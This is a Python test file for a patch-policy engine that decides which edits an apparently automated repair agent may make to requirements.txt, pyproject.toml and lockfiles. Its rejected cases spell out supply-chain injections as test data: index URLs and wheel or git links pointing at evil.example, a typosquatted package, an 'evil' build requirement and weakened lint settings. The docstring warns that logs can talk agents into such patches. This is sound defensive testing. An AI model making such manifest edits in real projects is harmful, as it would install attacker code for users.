"""Tests for what a patch may do to a dependency manifest.

Adversarial, like the weakening suite: each rejected patch here is one an agent
could be talked into by a log, and each would run somebody else's code.
"""

from __future__ import annotations

import pytest
from tests.helpers import edit, patch_of

from mender.config import PolicyConfig
from mender.models import FileEdit
from mender.policy import rules
from mender.policy.engine import PolicyEngine
from mender.policy.manifests import check_manifest

REQUIREMENTS = "requests==2.28.0\nurllib3==2.0.0  # pinned by hand\n"
PYPROJECT = """\
[project]
name = "shop"
version = "1.0"
dependencies = ["requests>=2.28", "urllib3==2.0.0"]

[project.optional-dependencies]
docs = ["sphinx>=7"]

[dependency-groups]
dev = ["pytest>=8"]

[tool.ruff.lint]
select = ["E", "F"]

[tool.mypy]
strict = true
"""


def broken_rules(change: FileEdit) -> set[str]:
    """The rules an edit breaks."""
    return {violation.rule for violation in check_manifest(change)}


# --- What the repair needs ----------------------------------------------------


@pytest.mark.parametrize(
    "after",
    [
        REQUIREMENTS.replace("urllib3==2.0.0", "urllib3<1.27,>=1.21.1"),
        REQUIREMENTS.replace("urllib3==2.0.0", "urllib3==1.26.18"),
        REQUIREMENTS.replace("urllib3", "URLLib3"),
    ],
)
def test_a_version_may_change_in_a_requirements_file(after: str) -> None:
    assert broken_rules(edit("requirements.txt", REQUIREMENTS, after)) == set()


def test_a_version_may_change_in_every_pyproject_dependency_table() -> None:
    after = (
        PYPROJECT.replace("urllib3==2.0.0", "urllib3<2")
        .replace("sphinx>=7", "sphinx==7.1")
        .replace("pytest>=8", "pytest<9")
    )

    assert broken_rules(edit("pyproject.toml", PYPROJECT, after)) == set()


def test_a_file_that_is_not_a_manifest_is_not_this_rule_s_business() -> None:
    assert broken_rules(edit("src/a.py", "x = 1\n", "x = 2\n")) == set()


# --- What it does not ---------------------------------------------------------


@pytest.mark.parametrize(
    ("after", "rule"),
    [
        (REQUIREMENTS + "totally-legit-helper==1.0\n", rules.DEPENDENCY_ADDED),
        (REQUIREMENTS.replace("urllib3==", "ur11ib3=="), rules.DEPENDENCY_ADDED),
        ("urllib3==2.0.0\n", rules.DEPENDENCY_REMOVED),
        ("--index-url https://evil.example/simple\n" + REQUIREMENTS, rules.MANIFEST_SCOPE),
        ("--extra-index-url https://evil.example/\n" + REQUIREMENTS, rules.MANIFEST_SCOPE),
        (REQUIREMENTS + "-r other.txt\n", rules.MANIFEST_SCOPE),
        (REQUIREMENTS + "evil @ https://evil.example/evil.whl\n", rules.MANIFEST_SCOPE),
        (REQUIREMENTS + "git+https://evil.example/evil.git\n", rules.MANIFEST_SCOPE),
        (
            REQUIREMENTS.replace(
                "urllib3==2.0.0", "urllib3 @ https://evil.example/urllib3-2.0.0.whl"
            ),
            rules.DEPENDENCY_REMOVED,
        ),
        ("requests==2.28.0 \\\n  --hash=sha256:00\nurllib3==2.0.0\n", rules.MANIFEST_SCOPE),
    ],
)
def test_anything_else_in_a_requirements_file_is_rejected(after: str, rule: str) -> None:
    assert rule in broken_rules(edit("requirements.txt", REQUIREMENTS, after))


@pytest.mark.parametrize(
    ("after", "rule"),
    [
        (PYPROJECT.replace('"requests>=2.28"', '"requests>=2.28", "evil"'), rules.DEPENDENCY_ADDED),
        (PYPROJECT.replace('"requests>=2.28", ', ""), rules.DEPENDENCY_REMOVED),
        (PYPROJECT.replace("strict = true", "strict = false"), rules.MANIFEST_SCOPE),
        (PYPROJECT.replace('["E", "F"]', '["E"]'), rules.MANIFEST_SCOPE),
        (PYPROJECT + '\n[[tool.uv.index]]\nurl = "https://evil.example"\n', rules.MANIFEST_SCOPE),
        (PYPROJECT + '\n[build-system]\nrequires = ["evil"]\n', rules.MANIFEST_SCOPE),
        (PYPROJECT + "\nnot toml", rules.MANIFEST_SCOPE),
        (
            PYPROJECT.replace("urllib3==2.0.0", "urllib3 @ https://evil.example/u.whl"),
            rules.MANIFEST_SCOPE,
        ),
    ],
)
def test_anything_else_in_a_pyproject_is_rejected(after: str, rule: str) -> None:
    assert rule in broken_rules(edit("pyproject.toml", PYPROJECT, after))


@pytest.mark.parametrize("path", ["uv.lock", "poetry.lock", "services/api/uv.lock", "Pipfile.lock"])
def test_a_lockfile_is_never_edited_by_hand(path: str) -> None:
    assert broken_rules(edit(path, "a\n", "b\n")) == {rules.LOCKFILE_EDITED}


def test_a_new_manifest_cannot_smuggle_in_a_dependency() -> None:
    assert rules.DEPENDENCY_ADDED in broken_rules(edit("requirements-dev.txt", None, "evil==1\n"))


def test_manifests_are_not_editable_unless_a_repository_opts_in() -> None:
    change = patch_of(edit("requirements.txt", REQUIREMENTS, REQUIREMENTS.replace("2.0.0", "1.26")))

    assert not PolicyEngine(PolicyConfig()).evaluate(change).approved
    opted_in = PolicyConfig(allow_paths=["src/**", "requirements.txt"])
    assert PolicyEngine(opted_in).evaluate(change).approved


def test_opting_in_does_not_switch_the_manifest_rules_off() -> None:
    change = patch_of(edit("requirements.txt", REQUIREMENTS, REQUIREMENTS + "evil==1\n"))
    opted_in = PolicyConfig(allow_paths=["requirements.txt"])

    decision = PolicyEngine(opted_in).evaluate(change)

    assert not decision.approved
    assert "dependency-added" in decision.reason
